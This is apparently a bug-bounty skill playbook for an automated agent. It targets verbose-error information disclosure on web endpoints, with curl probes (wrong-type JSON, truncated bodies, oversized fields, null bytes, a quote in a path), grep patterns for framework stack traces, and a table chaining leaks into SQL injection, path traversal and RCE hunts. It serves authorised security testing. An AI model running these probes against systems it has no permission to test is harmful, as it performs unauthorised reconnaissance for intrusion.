---
name: hunt-exceptional-conditions
description: "Hunt mishandling of exceptional conditions — feed an endpoint malformed/unexpected input (wrong type, broken JSON, oversized field, null byte) and make it fail OPEN or leak internals: a verbose stack-trace / framework error page that discloses ORM internals, server file paths, library versions, or a language traceback. Use on any input-accepting endpoint (JSON APIs, forms, query params). Medium-High when the leak exposes internal structure that arms a deeper attack."
report_count: 0
sources: hackerone_public
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "JSON APIs expecting typed fields (POST /api/*)"
  - "endpoints with numeric/id path or query params (/item/{id}, ?page=)"
  - "search / filter / sort params"
  - "file or content-type sensitive uploads"
requires:
  - "endpoint that parses user-controlled input"
skip_if:
  - "target returns generic error responses for all malformed input"
related_skills:
  hunt-sqli: "disclosed SQL error → confirms injection point for SQLi"
  hunt-lfi: "disclosed absolute path → arms path traversal"
  hunt-rce: "disclosed framework version → CVE lookup for RCE"

## GRAPH

### 1. BASELINE_RESPONSE
type: act
action: "Send a valid request and record the normal response as reference"
run: |
  curl -s -o /tmp/exc_baseline -w "status:%{http_code} size:%{size_download}\n" \
    -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" \
    -d '{"rating":5,"comment":"normal input"}'

### 2. WRONG_TYPE_PROBE
type: probe
action: "Send wrong types — array for string, object for number, string for number"
run: |
  for BODY in \
    '{"rating":"notanumber","comment":[1,2,3]}' \
    '{"rating":{},"comment":"test"}' \
    '{"rating":null}' \
    '{"rating":true,"comment":false}'; do
    RESP=$(curl -s -w "\n---STATUS:%{http_code}---" -X POST "https://$TARGET/$ENDPOINT" \
      -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" -d "$BODY")
    echo "PAYLOAD: $BODY"
    echo "$RESP" | head -20
    echo "==="
  done
pass: "response contains stack trace, framework error page, or internal paths" → 5. CLASSIFY_LEAK
fail: "clean generic error response" → 3. MALFORMED_BODY_PROBE

### 3. MALFORMED_BODY_PROBE
type: probe
action: "Send malformed request bodies — truncated JSON, wrong Content-Type, oversized fields"
run: |
  # Truncated JSON
  curl -s -X POST "https://$TARGET/$ENDPOINT" -H "Content-Type: application/json" -d '{"rating":5,"comm'
  # Wrong Content-Type
  curl -s -X POST "https://$TARGET/$ENDPOINT" -H "Content-Type: text/xml" -d '<rating>5</rating>'
  # Oversized field
  curl -s -X POST "https://$TARGET/$ENDPOINT" -H "Content-Type: application/json" \
    -d "{\"comment\":\"$(python3 -c "print('A'*100000)")\"}"
  # Null byte
  curl -s "https://$TARGET/$ENDPOINT/%00" -H "Cookie: $SESSION_COOKIE"
pass: "verbose error / stack trace in response" → 5. CLASSIFY_LEAK
fail: "clean error" → 4. PATH_ERROR_PROBE

### 4. PATH_ERROR_PROBE
type: probe
action: "Send path-based error triggers"
run: |
  curl -s "https://$TARGET/item/'" -H "Cookie: $SESSION_COOKIE"
  curl -s "https://$TARGET/item/%00" -H "Cookie: $SESSION_COOKIE"
  curl -s "https://$TARGET/item/-1" -H "Cookie: $SESSION_COOKIE"
  curl -s "https://$TARGET/item/99999999999999999" -H "Cookie: $SESSION_COOKIE"
pass: "verbose error in response" → 5. CLASSIFY_LEAK
fail: "all clean errors" → 7. NOT_VULNERABLE

### 5. CLASSIFY_LEAK
type: decide
action: "Identify what the error page discloses"
conditions:
  - "SequelizeDatabaseError / node_modules/sequelize / JS stack with paths" → 6. WRITE_FINDING
  - "PHP Warning ... /var/www/.../file.php on line N" → 6. WRITE_FINDING
  - "Traceback (most recent call last) / werkzeug.exceptions" → 6. WRITE_FINDING
  - "at com.app.Foo(Foo.java:42) stack frames" → 6. WRITE_FINDING
  - "Server Error in '/' Application / System.XxxException (YSOD)" → 6. WRITE_FINDING
  - "clean JSON error with no internals" → 7. NOT_VULNERABLE
note: "Capture the EXACT leaked artifact (path, ORM class, version, stack frame) — that's the evidence"

### 6. WRITE_FINDING
type: report
severity: Medium
title: "Information Disclosure — Verbose Error on {endpoint}"
evidence:
  - "exact stack trace / framework error page in response body"
  - "specific leaked artifacts: internal paths, library versions, ORM details, SQL queries"
  - "the malformed request that triggered the error"
escalate:
  - "disclosed SQL error → hunt-sqli (confirmed injection point)"
  - "disclosed absolute path → hunt-lfi (path traversal armed)"
  - "disclosed framework version → CVE lookup for hunt-rce"

### 7. NOT_VULNERABLE
type: report
severity: none
action: "Endpoint handles errors correctly with generic responses. Record and move on."

## PAYLOADS

### wrong_type
context: "Type confusion to trigger unhandled exceptions"
values: |
  {"rating":"notanumber","comment":[1,2,3]}
  {"quantity":{}}
  {"id":null}
  {"field":true}

### malformed_body
context: "Malformed requests to trigger parser errors"
values: |
  {"truncated": "json  (incomplete)
  <xml>wrong</content-type>
  AAAA...100K chars (overflow)
  %00 (null byte in path)

### error_signatures
context: "Grep patterns to detect framework error disclosure"
values: |
  SequelizeDatabaseError|node_modules/sequelize
  <b>Warning</b>.*\.php on line
  Traceback \(most recent call last\)
  at com\.\w+\.\w+\(.*\.java:\d+\)
  Server Error in '/' Application
  werkzeug\.exceptions

## VALIDATION

Before reporting:
1. Response body contains actual internal structure disclosure (not just "500 Internal Server Error")
2. Capture the specific leaked artifact: path, class name, version, SQL query, stack frame
3. Note what the leak enables for deeper attacks (the finding's real value is as recon)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Leaked SQL query in error | hunt-sqli | Confirmed injection point with query structure |
| Leaked absolute server path | hunt-lfi | Path traversal with known filesystem layout |
| Leaked framework/library version | hunt-rce | CVE lookup for version-specific RCE |
| Leaked ORM internals (table/column names) | hunt-sqli, hunt-idor | Targeted SQL injection or object reference |
